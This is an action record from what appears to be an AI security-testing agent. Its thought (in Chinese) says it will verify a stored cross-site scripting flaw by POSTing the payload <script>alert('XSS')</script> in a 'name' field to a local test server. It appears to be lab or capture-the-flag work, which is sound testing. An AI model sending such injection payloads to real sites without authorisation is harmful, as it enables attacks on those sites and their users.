# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 浏览器不可用，改用HTTP请求验证POST name字段存储型XSS

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 测试POST name字段XSS反射与存储行为","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32787","body":"name=\u003cscript\u003ealert('XSS')\u003c/script\u003e","concurrent":3,"keyword":"XSS","max-body-size":4096,"method":"POST","paths":"/page\n/page\n/page","redirect-times":3,"timeout":10},"human_readable_thought":"浏览器不可用，改用HTTP请求验证POST name字段存储型XSS","identifier":"post_name_xss_verify"}
```

